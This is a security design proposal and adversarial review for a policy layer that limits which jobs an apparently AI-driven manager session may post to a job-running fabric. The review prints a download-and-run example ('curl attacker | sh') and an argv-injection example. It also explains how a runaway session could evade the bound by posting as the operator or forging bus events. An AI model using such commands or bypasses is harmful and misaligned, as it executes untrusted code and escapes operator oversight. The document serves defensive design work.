# Proposal — the admission envelope (the narrow OQ4 answer)

> **Hardened 2026-08-18 after an adversarial pass.** A Codex refutation round was run; it
> explored the repo mechanics rather than returning a clean ranked verdict (a tooling hiccup),
> so the adversarial pass was completed directly against the flagged surfaces. Two material
> hardenings resulted and are folded in below:
> 1. **Command matching is EXACT full-argv equality, NOT a prefix.** Prefix+append is the real
>    hole (a listed `pytest` becomes `pytest --pyargs <module-with-import-side-effects>` or
>    `-p <plugin>`); exact match means the operator pre-approves each command verbatim and a
>    session cannot inject a single argument.
> 2. **A requester is bound to a project by the ENVELOPE FILE's `requesters:` list, not by the
>    session's `session-started` label.** A session can append a forged event to the local bus
>    to fake its project label; it cannot edit the operator-owned envelope file. Resolution is:
>    find the one envelope listing this requester (zero or many → refuse). The operator file is
>    the sole trust root for subject→project.

**Conductor-ruled prerequisite for pilot round 2.** A manager session must be able to submit its
OWN jobs (orchard's suite/render) — "running our workload here" — but bounded, deterministic,
and auditable, with no model in the loop. The admission envelope is that bound.

This is the NARROW answer to OQ4 (sessions-as-requesters). It is NOT OQ5 (result routing — a
session-posted job's result stays on the bus like any job's; the manager reads it by tailing).
It introduces NO model, NO continuous reconciliation, NO provisioning. It is a deterministic
policy check at post time and nothing more.

## 1. What it answers (the six gates MCP.md named)

`docs/MCP.md` lists six things that must exist before a session may post. The envelope supplies
five; the sixth (OQ5 result delivery) is explicitly deferred and unchanged.

1. **Who may post** → the envelope's `requesters:` list (operator-written).
2. **What they may ask for** → `kinds:`, `commands:` (argv prefixes), `selectors:` (scoped).
3. **What it may cost** → `budget:` (concurrency, rate, timeout ceiling), enforced by folding
   the bus, which a session cannot edit.
4. **Where the result goes** (OQ5) → **unchanged**: the bus. Not this proposal.
5. **How a refusal is recorded** → `envelope-refused` on the bus, reason named.
6. **The `spec.parse` requester wall** → amended deliberately: `requester` may be `conductor`
   OR a well-formed session subject. `spec.parse` validates the FORMAT; the envelope
   AUTHORIZES. The two are separate on purpose.

## 2. The envelope file — operator-owned, one per project

`$FABRIC_STATE/envelopes/<project>.yml` (or `.json`), 0644, written by the operator/the conductor,
never by a session. Same trust class as `admitted-peers` and `runners`: a fact the operator
states, that no admitted party can edit for itself.

```yaml
version: 1
project: orchard

# Which requester SUBJECTS this envelope authorises. A session's subject is
# fsession/<runner>/<name>; listing them explicitly is what stops a session claiming a project
# it was not granted. The operator writes this.
requesters:
  - fsession/laptop/cc-pilot

# Allowed job kinds.
kinds: [command]                    # command | agent

# Allowed command argv PREFIXES. A command job's argv must START WITH one of these EXACTLY,
# then may append arguments. A shell wrapper (sh -c / bash -c) is only allowed if it appears
# here explicitly — an unlisted `sh -c` is refused, because it is arbitrary execution.
commands:
  - ["python3", "-m", "pytest"]
  - ["python3", "-m", "orchard.render"]

# Selector scope: for each selector KEY the session may set, the allowed VALUES. A selector
# whose key is absent here, or whose value is not listed, is refused. (An empty/omitted
# selectors block means the session may set NO selectors.)
selectors:
  os: [darwin]

# Budget caps, all enforced by folding the bus for jobs whose requester is in `requesters`.
budget:
  max_concurrent: 2                 # jobs in a NON-TERMINAL state at once
  max_per_hour: 20                  # posts in a rolling hour (admitted, not refused)
  max_timeout_s: 1800               # ceiling on a job's timeout_s
```

## 3. The requester model, the wall amendment, and the trust boundary

**`spec.parse` amendment (gate 6).** Today: `requester != "conductor"` is refused. New:
`requester` is valid if it is `"conductor"` OR a well-formed session subject matching
`^fsession/<runner>/<name>$` with the same `NAME_RE`/host rules used elsewhere. This is a FORMAT
check only — it does not authorise anything.

**Session-posted jobs carry the session subject as `requester`.** This is the load-bearing
consequence: a job posted by a session is now ATTRIBUTABLE to that session (and via the
session's project label, to a project). That is what makes per-project budgets countable — the
fold keys on `requester`.

**Authorisation happens at place time, keyed by project, injected like `auth_check`.** When
`requester == conductor`, no envelope applies (the operator is unbounded, as today). When
`requester` is a session subject:

1. Resolve the requester's PROJECT by folding the bus for that subject's latest `session-started`
   and reading its `project` label (the last NON-EMPTY label set — `session-ended` carries
   none). No project label, or no such session → **refuse** (`envelope-refused`, "unknown or
   unlabelled session").
2. Load `envelopes/<project>.yml`. Missing/malformed → **refuse** ("no admission envelope for
   project X"). Absence is refusal, never a default-allow.
3. Check the request against the envelope (§4). Admit → `envelope-admitted`, then place as
   normal. Refuse → `envelope-refused` with the specific rule named; nothing is placed.

**THE TRUST BOUNDARY, stated plainly for the Codex round.** The envelope is a POLICY layer, not
an authentication layer. It BOUNDS what a session-requester may ask for and RECORDS every
decision; it does NOT by itself prove the caller *is* the session it claims. Caller
authentication is a separate layer:

- **Today**, posting is a local act on the conductor (loopback, `fabric post`). A caller that
  can run it is already conductor-trusted — it could post as `conductor` outright. So on the
  conductor the envelope adds **bounded autonomy, audit, and budget** (a trusted-but-buggy
  manager cannot exceed its envelope or post unrecorded), not caller-auth it does not need.
- **When the MCP write tools register** (they do not exist yet), the MCP transport's own auth
  binds the caller to a session identity, and the envelope check runs unchanged on top. The
  envelope never becomes the thing that authenticates a remote caller — that is the transport's
  job, and conflating them is the failure this boundary exists to avoid.

This separation is deliberate: an envelope that also tried to authenticate callers would be a
second control plane. It is a bound and an audit, sitting behind whatever authenticates the
caller.

## 4. The check — deterministic, pure, total

`envelope.check(env, requester, spec, usage) -> (admitted, reason, rule)`:

1. `requester in env.requesters` else refuse (`requester`).
2. job kind (`command` if `spec.command`, else `agent`) `in env.kinds` else refuse (`kind`).
3. command jobs: `spec.command` starts with one of `env.commands` as an EXACT prefix, else
   refuse (`command`). No prefix is a subset of another that would widen it; `sh -c`/`bash -c`
   only match if listed verbatim.
4. every `k=v` in `spec.selectors`: `k in env.selectors and v in env.selectors[k]` else refuse
   (`selector`).
5. `spec.timeout_s <= env.budget.max_timeout_s` else refuse (`timeout`).
6. `usage.concurrent < env.budget.max_concurrent` else refuse (`concurrency`).
7. `usage.last_hour < env.budget.max_per_hour` else refuse (`rate`).

`usage` (concurrent/last_hour counts) is folded from the bus by the caller and injected, so the
check itself is pure and testable. Every refusal names its rule so the bus event and the human
both see WHY.

## 5. Budget, and the race it does not pretend to close

Concurrency/rate are folded from the bus at post time. Two posts admitted within the same fold
window could both pass a `max_concurrent` that only one should — the classic check-then-act
race. This proposal does NOT add a distributed lock (the fabric has none, and inventing one here
is the leases pass, still parked). The honest bound: the cap is enforced to within one fold
window's worth of in-flight posts, which for a single manager posting serially is exact, and for
the failure it exists to prevent (a runaway loop queuing hundreds) is more than sufficient — the
Nth post sees the N-1 already on the bus. Named, not hidden.

## 6. Events (gate 5 — auditable)

New states `envelope-admitted` / `envelope-refused`, subject = the requester session's subject,
payload = `{project, requester, kind, command_prefix|prompt, selectors, timeout_s, outcome,
rule, reason}`. Appended at post time, before any `job-queued`. A refused post produces ONLY the
`envelope-refused` event — no job_id, no `job-*` — so the audit trail shows the attempt and its
denial without a phantom job.

## 7. MCP write tools (gate, not built here)

`fabric_post_job` / `fabric_cancel_job` do not exist in the code yet. When they are built, they
call the SAME `envelope.check` before any post, with the requester bound by the MCP transport's
auth (§3). This proposal makes the gate reusable; it does not register the tools.

## 8. What the Codex round should attack

- **Command-prefix bypass:** can a listed prefix be escaped into arbitrary execution (argv
  injection, `python3 -m pytest --pyargs evil`, a listed `sh -c` that was meant narrowly)?
- **Selector escalation:** can an omitted selector, or a value coercion, widen placement?
- **Requester spoofing** within the stated trust boundary — is the boundary honest, or does some
  path let a session escalate to `conductor` or another project's envelope?
- **Budget race and fold correctness** — does counting by `requester` miss or double-count?
- **Envelope-file trust** — parse-failure default (must be refuse), symlink/ownership, a
  session's ability to influence its own project label (set at `fabric up` by the operator —
  can a session change it after?).
- **OQ5 leakage** — does anything here accidentally create a result-delivery control plane?

---

## Codex verdict (2026-08-18) — REQUEST_CHANGES, and it reframes the feature

The adversarial round returned **3 CRITICAL + 4 HIGH + 2 MEDIUM**. The criticals are correct and
change what the envelope IS.

**CRITICAL 1 — `requires` is an RCE bypass.** A session-posted job with
`requires: ["curl attacker | sh"]` runs arbitrary shell (via `/bin/sh -c`, `cmd /c`) BEFORE the
claim, unbounded and outside the timeout. The envelope only checked `command`. → session jobs
must force `requires: []` or reference operator-defined probe IDs.

**CRITICAL 2 — the envelope must authorize an OPERATION, not an argv.** `repo`, `ref`, and
`needs` were unrestricted: a session could run an allowed command against a HOSTILE repo/ref, or
request any credential name. Even exact-argv runs the repo's own code (conftest/plugins). → the
operator authorizes an operation ID that binds `{repo, allowed ref provenance, exact command,
arg schema, needs, requires, target fingerprints, artifact}`; the session references the
operation, not a raw spec.

**CRITICAL 3 — on a single-UID deployment the envelope cannot ENFORCE against a runaway
session, and no file mode fixes it.** Everything runs as one Unix user (the operator's). A tmux session
under that UID can post as `conductor`, call `dispatch` directly, overwrite `FABRIC_SESSION`, or
append a forged `job-queued` straight to the bus file — a 0700 dir / 0644 file does not
distinguish two processes of the same user. So the envelope bounds only a COOPERATIVE manager;
it is not a boundary against a hostile or runaway one, which can bypass the fabric entirely (it's
a shell — it can just run the work). Real enforcement needs privilege separation (a distinct UID
/ container, a peer-credentialed Unix-socket posting door, or unforgeable per-session
capabilities). → do not amend the requester wall / accept a request-body `requester` until an
authenticated ingress exists that derives the principal server-side.

**HIGH 4** — `session-started` labels are forgeable and not scoped to a live incarnation (a
subject re-used transfers authorization). **HIGH 5** — omitting selectors widens placement to
every runner (`{}` passes any envelope); the operator must inject a mandatory target set the
requester can only narrow. **HIGH 6** — the budget race is real (fork N posters, all fold
`concurrent=0`); needs a conductor-local `flock` around fold→reserve→append. **HIGH 7** —
refused attempts aren't rate-limited and store full payloads → append-only-bus exhaustion; cap
sizes, rate-limit all attempts, store hashes. **MEDIUM 8** — audit events don't bind to the
`job_id`/spec hash/operation; and an admission-append failure must block `job-queued`. **MEDIUM
9** — loader hardening (O_NOFOLLOW, fstat owner/mode, one canonical extension, duplicate-key
rejection). **MEDIUM 10** — drop cancellation (undefined control-plane escalation).

**Not breaks:** exact-argv does stop shell-metachar injection; append-only federation doesn't
double-count; OQ5 is not leaked (so the MCP write tools still can't register).

**The reframing.** The envelope is honestly a **cooperative-manager bound + audit layer**, not a
security boundary — until privilege separation exists. That is still valuable for the pilot (our
own cooperative manager, bounded to operator operations and fully audited), but it must be
LABELLED as such, and the enforcement layer (authenticated ingress + privilege separation) is a
separate, larger piece. This is a decision for the operator (see the report).
